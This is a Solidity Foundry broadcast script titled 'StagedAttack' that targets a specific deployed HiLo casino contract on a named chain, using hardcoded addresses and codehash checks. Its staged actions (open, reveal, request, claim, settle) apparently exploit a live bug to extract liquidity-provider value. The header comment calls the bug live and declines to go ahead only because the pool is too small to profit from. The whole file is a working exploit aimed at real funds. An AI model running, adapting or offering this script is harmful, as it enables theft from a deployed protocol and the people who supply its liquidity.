// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface VmS {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
}
interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
}
interface IArbSysS { function arbBlockNumber() external view returns (uint256); }
interface IHiLoS {
    function stake(uint256) external;
    function requestUnstake(uint256) external;
    function claimUnstake() external returns (uint256);
    function start(uint256) external returns (uint256);
    function reveal(uint256) external returns (uint256);
    function settleExpired(uint256) external;
    function poolBalance() external view returns (uint128);
    function lockedLiability() external view returns (uint128);
    function totalShares() external view returns (uint256);
    function totalStreaks() external view returns (uint256);
    function availableLiquidity() external view returns (uint256);
    function stakerShares(address) external view returns (uint256);
    function exits(address) external view returns (uint128 shares, uint128 value, uint64 readyBlock);
    function paused() external view returns (bool);
    function version() external view returns (uint256);
    function token() external view returns (address);
}

/// @notice EX-180 EL-Casino V6 HiLo LP-exit staged broadcast script (Robinhood Chain, chainId 4663).
/// NO-GO: bug is live, but WTF/WETH pool holds only 0.0001804 WETH ($0.28); net after gas/bridge is negative.
/// Stages (env ACTION): open | reveal | request | claim | settle.
/// Default mode is simulation only; broadcast requires run.sh --broadcast + CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX180.
contract StagedAttack {
    VmS constant vm = VmS(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant GAME = 0x7Fa82e87c6b72c323aA60E215376450A30536d61;
    address constant WTF = 0x334eCF7C48AF13c035d17856f980699Aa76f47fd;
    address constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address constant POOL = 0x8c0C346DB1fC61C710e45fe50A767a50febee776;
    bytes32 constant GAME_CODEHASH = 0x4ec4f84b659620c135dd2f9dde49a6376224cf72e7f543307a8880440063ea10;
    bytes32 constant WTF_CODEHASH = 0x48370e81416e49d4b3d10891471825ca7a6bd6fc074dc4404c9e465bf55a391b;
    uint256 constant PIN_POOL_WETH = 180423336844860;

    event log_named_address(string key, address val);
    event log_named_uint(string key, uint256 val);

    function _preflight(address sender) internal {
        require(block.chainid == 4663, "wrong chain id (expect 4663)");
        require(GAME.codehash == GAME_CODEHASH, "game bytecode changed");
        require(WTF.codehash == WTF_CODEHASH, "token bytecode changed");
        require(IHiLoS(GAME).version() == 6, "not V6");
        require(!IHiLoS(GAME).paused(), "game paused");
        require(IHiLoS(GAME).token() == WTF, "token mismatch");
        emit log_named_address("sender", sender);
        emit log_named_uint("poolBalance", uint256(IHiLoS(GAME).poolBalance()));
        emit log_named_uint("lockedLiability", uint256(IHiLoS(GAME).lockedLiability()));
        emit log_named_uint("totalShares", IHiLoS(GAME).totalShares());
        emit log_named_uint("totalStreaks", IHiLoS(GAME).totalStreaks());
        emit log_named_uint("pool_WETH_exit_liquidity_wei", IERC20S(WETH).balanceOf(POOL));
        emit log_named_uint("pin_pool_WETH_wei", PIN_POOL_WETH);
    }

    function run() external returns (uint256 payout) {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        string memory action = vm.envString("ACTION");
        _preflight(sender);

        if (_eq(action, "open")) {
            require(IHiLoS(GAME).lockedLiability() == 0, "locked liability already nonzero (state changed)");
            uint256 A = vm.envOr("STAKE_A", uint256(2_000_000 ether));
            uint256 N = vm.envOr("N_BETS", uint256(20));
            require(IERC20S(WTF).balanceOf(sender) >= A, "sender WTF below STAKE_A");
            emit log_named_uint("STAKE_A", A);
            emit log_named_uint("N_BETS", N);
            vm.startBroadcast(pk);
            if (IERC20S(WTF).allowance(sender, GAME) < A) IERC20S(WTF).approve(GAME, type(uint256).max);
            IHiLoS(GAME).stake(A);
            for (uint256 i = 0; i < N; ++i) {
                uint256 b = (IHiLoS(GAME).availableLiquidity() * 199) / 10000;
                uint256 id = IHiLoS(GAME).start(b);
                emit log_named_uint("started_bet_id", id);
                emit log_named_uint("bet_amount", b);
            }
            vm.stopBroadcast();
        } else if (_eq(action, "reveal")) {
            uint256 N = vm.envOr("N_BETS", uint256(20));
            uint256 total = IHiLoS(GAME).totalStreaks();
            require(total >= N, "not enough streaks");
            uint256 startId = vm.envOr("START_ID", total - N);
            require(startId + N <= total, "START_ID+N beyond totalStreaks");
            // Reveal is permissionless; requires at least REVEAL_DELAY=2 L2 blocks after start.
            vm.startBroadcast(pk);
            for (uint256 i = startId; i < startId + N; ++i) {
                IHiLoS(GAME).reveal(i);
                emit log_named_uint("revealed_bet_id", i);
            }
            vm.stopBroadcast();
        } else if (_eq(action, "request")) {
            uint256 shares = IHiLoS(GAME).stakerShares(sender);
            require(shares > 0, "no staker shares for sender");
            vm.startBroadcast(pk);
            IHiLoS(GAME).requestUnstake(shares);
            vm.stopBroadcast();
            emit log_named_uint("requested_shares", shares);
        } else if (_eq(action, "claim")) {
            (uint128 shares, uint128 value, uint64 readyBlock) = IHiLoS(GAME).exits(sender);
            require(shares > 0, "no exit request");
            uint256 nowB = IArbSysS(address(0x64)).arbBlockNumber();
            emit log_named_uint("arb_block_number", nowB);
            emit log_named_uint("exit_ready_block", uint256(readyBlock));
            emit log_named_uint("exit_recorded_value", uint256(value));
            require(nowB >= uint256(readyBlock), "TooEarly: wait EXIT_DELAY=244 L2 blocks");
            vm.startBroadcast(pk);
            payout = IHiLoS(GAME).claimUnstake();
            vm.stopBroadcast();
            emit log_named_uint("claimed_WTF", payout);
        } else if (_eq(action, "settle")) {
            uint256 steps = vm.envOr("STEPS", uint256(100));
            uint256 nowB = IArbSysS(address(0x64)).arbBlockNumber();
            emit log_named_uint("arb_block_number", nowB);
            emit log_named_uint("locked_before", uint256(IHiLoS(GAME).lockedLiability()));
            vm.startBroadcast(pk);
            IHiLoS(GAME).settleExpired(steps);
            vm.stopBroadcast();
            emit log_named_uint("locked_after", uint256(IHiLoS(GAME).lockedLiability()));
        } else {
            revert("ACTION must be open|reveal|request|claim|settle");
        }
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
